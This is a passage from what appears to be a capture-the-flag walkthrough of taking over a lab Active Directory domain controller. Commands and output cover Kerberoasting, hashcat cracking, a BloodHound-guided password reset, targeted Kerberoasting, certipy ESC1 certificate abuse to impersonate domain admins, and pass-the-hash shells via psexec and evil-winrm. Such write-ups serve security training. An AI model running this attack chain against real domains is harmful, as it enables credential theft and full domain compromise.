|   Check 4 (port 39914/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-time:
|   date: 2026-12-02T09:16:36
|_  start_date: N/A
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
```

Domain : `hacksmarter.local`

Computer Name : `DC01`

Services : `DNS , Keberos , SMB , RPC , RDP , LDAP , LDAPS`

* FIrst generate hosts file

```
└─# nxc smb 10.0.20.73 --generate-hosts-file hosts.txt
SMB         10.0.20.73      445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)
```

### Kerberos

#### Kerberoasting

```
impacket-GetUserSPNs hacksmarter.local/faraday:hacksmarter123 -dc-ip 10.0.20.73 -request
```

```
└─# impacket-GetUserSPNs hacksmarter.local/faraday:hacksmarter123 -dc-ip 10.0.20.73 -request
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

ServicePrincipalName            Name     MemberOf  PasswordLastSet             LastLogon  Delegation
------------------------------  -------  --------  --------------------------  ---------  ----------
AI/blackwall.hacksmarter.local  alt.svc            2025-09-21 20:37:42.894050  <never>

[-] CCache file is not found. Skipping...
$krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local/alt.svc*<REDACTED>
```

#### Cracking

```
hashcat -m 13100 krb_hash.txt /usr/share/wordlists/rockyou.txt -O
```

```
└─# hashcat -m 13100 krb_hash.txt /usr/share/wordlists/rockyou.txt -O
hashcat (v8.0.0) starting

nvmlDeviceGetFanSpeed(): Not Supported

CUDA API (CUDA 13.2)
====================
* Device #01: NVIDIA GeForce RTX 5060 Laptop GPU, 7011/7702 MB, 26MCU

OpenCL API (OpenCL 3.0 CUDA 13.2.88) - Platform #1 [NVIDIA Corporation]
=======================================================================
* Device #02: NVIDIA GeForce RTX 5060 Laptop GPU, skipped

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #2 [The pocl project]
====================================================================================================================================================
* Device #03: cpu-skylake-avx512-AMD Ryzen 9 8940HX with Radeon Graphics, skipped

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 31
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 51

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344392
* Bytes.....: 139921507

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 13 bits, 8192 entries, 0x00001fff mask, 32768 bytes
Rules: 1

Optimizers applied:
* Optimized-Kernel
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 594 MB (10253 MB free)

$krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local/alt.svc*<REDACTED>

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter....8d7653
Time.Started.....: Wed Dec  2 14:49:34 2026 (0 secs)
Time.Estimated...: Wed Dec  2 14:49:34 2026 (0 secs)
Kernel.Feature...: Optimized Kernel (password length 0-31 bytes)
Guess.Base.......: Feed (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:   170.5 MH/s (1.03ms) @ Accel:1023 Loops:1 Thr:32 Vec:1
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 851160/14344392 (5.93%)
Rejected.........: 24/851160 (0.01%)
Restore.Point....: 0/14344392 (0.00%)
Restore.Sub......: #01:0/0
Candidate.Engine.: Host Generator + PCIe
Candidates.#01...: 123456 -> monkybutt
Hardware.Mon.#01.: Temp: 45c Util:  0% Core:1552MHz Mem:12001MHz Bus:8

Started: Wed Dec  2 14:49:29 2026
Stopped: Wed Dec  2 14:49:34 2026
```

### SMB

```
└─# smbmap -u faraday -p hacksmarter123 -H dc01.hacksmarter.local -r

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB
[*] Established 1 SMB connections(s) and 1 authenticated session(s)

[+] IP: 10.0.20.73:445	Name: dc01.hacksmarter.local	Status: Authenticated
	Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	ADMIN$                                            	NO ACCESS	Remote Admin
	C$                                                	NO ACCESS	Default share
	IPC$                                              	READ ONLY	Remote IPC
	./IPC$
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	InitShutdown
	fr--r--r--                5 Mon Jan  1 05:53:28 1601	lsass
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	ntsvcs
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	scerpc
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-28c-0
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-388-0
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	epmapper
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-1f8-0
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	LSM_API_service
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-3bc-0
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	eventlog
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-4c4-0
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	atsvc
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	TermSrv_API_service
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	Ctx_WinStation_API_service
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-658-0
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-28c-1
	fr--r--r--                4 Mon Jan  1 05:53:28 1601	wkssvc
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	SessEnvPublicRpc
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-928-0
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	RpcProxy\53741
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	2324037deee075da
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	RpcProxy\593
	fr--r--r--                4 Mon Jan  1 05:53:28 1601	srvsvc
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	spoolss
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-818-0
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	netdfs
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-284-0
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-8c0-0
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	W32TIME_ALT
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-a10-0
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	cert
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-96c-0
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	PIPE_EVENTROOT\CIMV2SCM EVENT PROVIDER
	NETLOGON                                          	READ ONLY	Logon server share
	./NETLOGON
	dr--r--r--                0 Sun Sep 21 08:21:09 2025	.
	dr--r--r--                0 Sun Sep 21 08:22:24 2025	..
	SYSVOL                                            	READ ONLY	Logon server share
	./SYSVOL
	dr--r--r--                0 Sun Sep 21 08:21:09 2025	.
	dr--r--r--                0 Sun Sep 21 08:21:09 2025	..
	dr--r--r--                0 Sun Sep 21 08:21:09 2025	hacksmarter.local
[*] Closed 1 connections
```

* No interesting `shares` nor `files` found!

## Bloodhound

### Collection

```
bloodhound-python -d hacksmarter.local -u alt.svc -p <REDACTED> -ns 10.0.20.73 -c all
```

```
└─# bloodhound-python -d hacksmarter.local -u alt.svc -p <REDACTED> -ns 10.0.20.73 -c all
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: hacksmarter.local
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc01.hacksmarter.local
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.hacksmarter.local
INFO: Found 16 users
INFO: Found 52 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.hacksmarter.local
INFO: Done in 01M 01S
```

### Analysis

* We see that our pwned user `alt.svc` has `generic write` perms over the user `yorinobu`

![alt.svc has genericall perms over yorinobu](<../.gitbook/assets/image (6).png>)

#### BloodyAD

```
└─# bloodyad --host 10.0.20.73 -d hacksmarter.local -u alt.svc -p <REDACTED> set password yorinobu password
[+] Password changed successfully!
```

* Now go to `bloodhound` and check about the user `yorinobu`

![yorinobu has generic all perms over soulkiller.svc](<../.gitbook/assets/image 1 (6).png>)

* For this we could use bloodyad again but idk why it didn’t work for me so i have done targetedKerberoast

{% embed url="https://github.com/ShutdownRepo/targetedKerberoast" %}

```
python3 targetedKerberoast.py -d hacksmarter.local -u yorinobu -p password --request-user soulkiller.svc -f john --dc-ip 10.0.20.73
```

```
└─$ python3 targetedKerberoast.py -d hacksmarter.local -u yorinobu -p password --request-user soulkiller.svc -f john --dc-ip 10.0.20.73
[*] Starting kerberoast attacks
[*] Attacking user (soulkiller.svc)
[+] Printing hash for (Soulkiller.svc)
Soulkiller.svc:<REDACTED>
```

## Escalation

### CertipyAD - ESC 01

```
certipy-ad find -u soulkiller.svc@hacksmarter.local -dc-ip 10.0.20.73 -vulnerable
```

```
└─$ certipy-ad find -u soulkiller.svc@hacksmarter.local -dc-ip 10.0.20.73 -vulnerable
Certipy v5.1.0 - by Oliver Lyak (ly4k)

Password:
[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 14 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'hacksmarter-DC01-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'hacksmarter-DC01-CA'
[*] Checking web enrollment for CA 'hacksmarter-DC01-CA' @ 'DC01.hacksmarter.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Saving text output to '20261202154141_Certipy.txt'
[-] Error writing output file: [Errno 13] Permission denied: '20261202154141_Certipy.txt'. Dumping to stdout instead
[-] Use -debug to print a stacktrace
Certificate Authorities
  0
    CA Name                             : hacksmarter-DC01-CA
    DNS Name                            : DC01.hacksmarter.local
    Certificate Subject                 : CN=hacksmarter-DC01-CA, DC=hacksmarter, DC=local
    Certificate Serial Number           : 1DBC9F9ECF287FB04FDE66106578611F
    Certificate Validity Start          : 2025-09-21 15:32:14+00:00
    Certificate Validity End            : 2030-09-21 15:42:14+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : HACKSMARTER.LOCAL\Administrators
      Access Rights
        ManageCa                        : HACKSMARTER.LOCAL\Administrators
                                          HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        ManageCertificates              : HACKSMARTER.LOCAL\Administrators
                                          HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Enroll                          : HACKSMARTER.LOCAL\Authenticated Users
Certificate Templates
  0
    Template Name                       : AI_Takeover
    Display Name                        : AI_Takeover
    Certificate Authorities             : hacksmarter-DC01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-09-21T16:16:36+00:00
    Template Last Modified              : 2025-09-21T16:16:36+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : HACKSMARTER.LOCAL\Soulkiller.svc
                                          HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : HACKSMARTER.LOCAL\Administrator
        Full Control Principals         : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Write Owner Principals          : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Write Dacl Principals           : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Write Property Enroll           : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
    [+] User Enrollable Principals      : HACKSMARTER.LOCAL\Soulkiller.svc
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.

[*] Wrote text output to 'stdout'
[*] Saving JSON output to '20261202154141_Certipy.json'
[-] Error writing output file: [Errno 13] Permission denied: '20261202154141_Certipy.json'. Dumping to stdout instead
[-] Use -debug to print a stacktrace
{
  "Certificate Authorities": {
    "0": {
      "CA Name": "hacksmarter-DC01-CA",
      "DNS Name": "DC01.hacksmarter.local",
      "Certificate Subject": "CN=hacksmarter-DC01-CA, DC=hacksmarter, DC=local",
      "Certificate Serial Number": "1DBC9F9ECF287FB04FDE66106578611F",
      "Certificate Validity Start": "2025-09-21 15:32:14+00:00",
      "Certificate Validity End": "2030-09-21 15:42:14+00:00",
      "Web Enrollment": {
        "http": {
          "enabled": false
        },
        "https": {
          "enabled": false,
          "channel_binding": null
        }
      },
      "User Specified SAN": "Disabled",
      "Request Disposition": "Issue",
      "Enforce Encryption for Requests": "Enabled",
      "Active Policy": "CertificateAuthority_MicrosoftDefault.Policy",
      "Permissions": {
        "Owner": "HACKSMARTER.LOCAL\\Administrators",
        "Access Rights": {
          "1": [
            "HACKSMARTER.LOCAL\\Administrators",
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ],
          "2": [
            "HACKSMARTER.LOCAL\\Administrators",
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ],
          "512": [
            "HACKSMARTER.LOCAL\\Authenticated Users"
          ]
        }
      }
    }
  },
  "Certificate Templates": {
    "0": {
      "Template Name": "AI_Takeover",
      "Display Name": "AI_Takeover",
      "Certificate Authorities": [
        "hacksmarter-DC01-CA"
      ],
      "Enabled": true,
      "Client Authentication": true,
      "Enrollment Agent": false,
      "Any Purpose": false,
      "Enrollee Supplies Subject": true,
      "Certificate Name Flag": [
        1
      ],
      "Enrollment Flag": [
        1,
        8
      ],
      "Private Key Flag": [
        16
      ],
      "Extended Key Usage": [
        "Client Authentication",
        "Secure Email",
        "Encrypting File System"
      ],
      "Requires Manager Approval": false,
      "Requires Key Archival": false,
      "Authorized Signatures Required": 0,
      "Schema Version": 2,
      "Validity Period": "1 year",
      "Renewal Period": "6 weeks",
      "Minimum RSA Key Length": 2048,
      "Template Created": "2025-09-21 16:16:36+00:00",
      "Template Last Modified": "2025-09-21 16:16:36+00:00",
      "Permissions": {
        "Enrollment Permissions": {
          "Enrollment Rights": [
            "HACKSMARTER.LOCAL\\Soulkiller.svc",
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ]
        },
        "Object Control Permissions": {
          "Owner": "HACKSMARTER.LOCAL\\Administrator",
          "Full Control Principals": [
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ],
          "Write Owner Principals": [
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ],
          "Write Dacl Principals": [
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ],
          "Write Property Enroll": [
            "HACKSMARTER.LOCAL\\Domain Admins",
            "HACKSMARTER.LOCAL\\Enterprise Admins"
          ]
        }
      },
      "[+] User Enrollable Principals": [
        "HACKSMARTER.LOCAL\\Soulkiller.svc"
      ],
      "[!] Vulnerabilities": {
        "ESC1": "Enrollee supplies subject and template allows client authentication."
      }
    }
  }
}
[*] Wrote JSON output to 'stdout'
```

* We see that we `esc 01` vuln with our pwned user `soulkiller.svc` has enrollment rights over that template

CA Name : `hacksmarter-DC01-CA`

Template Name : `AI_Takeover`

#### Explotation

* We request the `.pfx` file for the user `administrator`

```
certipy-ad req -u Soulkiller.svc@hacksmarter.local -p <REDACTED> -dc-ip 10.0.20.73 -ca hacksmarter-DC01-CA -template AI_Takeover -upn administrator@ha
cksmarter.local
```

```
└─# certipy-ad req -u Soulkiller.svc@hacksmarter.local -p <REDACTED> -dc-ip 10.0.20.73 -ca hacksmarter-DC01-CA -template AI_Takeover -upn administrator@ha
cksmarter.local
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 4
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@hacksmarter.local'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

* Now we get the `NTLM` hash of the `administrator`

```
certipy-ad auth -pfx administrator.pfx -dc-ip 10.0.20.73
```

```
└─# certipy-ad auth -pfx administrator.pfx -dc-ip 10.0.20.73
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@hacksmarter.local'
[*] Using principal: 'administrator@hacksmarter.local'
[*] Trying to get TGT...
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_KEY_EXPIRED(Password has expired; change password to reset)
[-] Use -debug to print a stacktrace
[-] See the wiki for more information
```

* But we get `password expired` error
* so we look for another administrator for the DC

![All the domain admins in hacksmarter.local domain](<../.gitbook/assets/image 2 (6).png>)

* We find the user `the_emperor` as an adminstrator on DC
* Now we request the `.pfx` file for the user `the_emperor`

```
certipy-ad req -u Soulkiller.svc@hacksmarter.local -p <REDACTED> -dc-ip 10.0.20.73 -ca hacksmarter-DC01-CA -template AI_Takeover -upn the_emperor@hacksmarter.local
```

```
└─# certipy-ad req -u Soulkiller.svc@hacksmarter.local -p <REDACTED> -dc-ip 10.0.20.73 -ca hacksmarter-DC01-CA -template AI_Takeover -upn the_emperor@hacksmarter.local
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 6
[*] Successfully requested certificate
[*] Got certificate with UPN 'the_emperor@hacksmarter.local'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'the_emperor.pfx'
[*] Wrote certificate and private key to 'the_emperor.pfx'
```

* Now we get the `NTLM` hash of the user `the_emperor`

```
certipy-ad auth -pfx the_emperor.pfx -dc-ip 10.0.20.73
```

```
└─# certipy-ad auth -pfx the_emperor.pfx -dc-ip 10.0.20.73
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'the_emperor@hacksmarter.local'
[*] Using principal: 'the_emperor@hacksmarter.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'the_emperor.ccache'
[*] Wrote credential cache to 'the_emperor.ccache'
[*] Trying to retrieve NT hash for 'the_emperor'
[*] Got hash for 'the_emperor@hacksmarter.local': <REDACTED>
```

## Shell as the\_emeperor

#### Psexec

```
impacket-psexec the_emperor@10.0.20.73 -hashes <REDACTED>
```

```
└─# impacket-psexec the_emperor@10.0.20.73 -hashes <REDACTED>
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Requesting shares on 10.0.20.73.....
[*] Found writable share ADMIN$
[*] Uploading file AwhnIfxp.exe
[*] Opening SVCManager on 10.0.20.73.....
[*] Creating service yGxL on 10.0.20.73.....
[*] Starting service yGxL.....
[*] Opening SVCManager on 10.0.20.73.....
[-] Error performing the uninstallation, cleaning up
```

* Since we have `AV` enabled on the DC we can’t get the shell using `psexec`

### evil-winrm

```
evil-winrm -i 10.0.20.73 -u the_emperor -H <REDACTED>
```

```
└─# evil-winrm -i 10.0.20.73 -u the_emperor -H <REDACTED>

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint
	
Info: Connection successful
*Evil-WinRM* PS C:\Users\the_emperor\Documents> cd C:\Users\Administrator\Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir

    Directory: C:\Users\Administrator\Desktop

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         6/21/2016   3:36 PM            527 EC2 Feedback.website
-a----         6/21/2016   3:36 PM            554 EC2 Microsoft Windows Guide.website
-a----         9/21/2025   3:31 PM             32 root.txt

*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
<REDACTED>
```

<figure><img src="../.gitbook/assets/image (20).png" alt=""><figcaption></figcaption></figure>
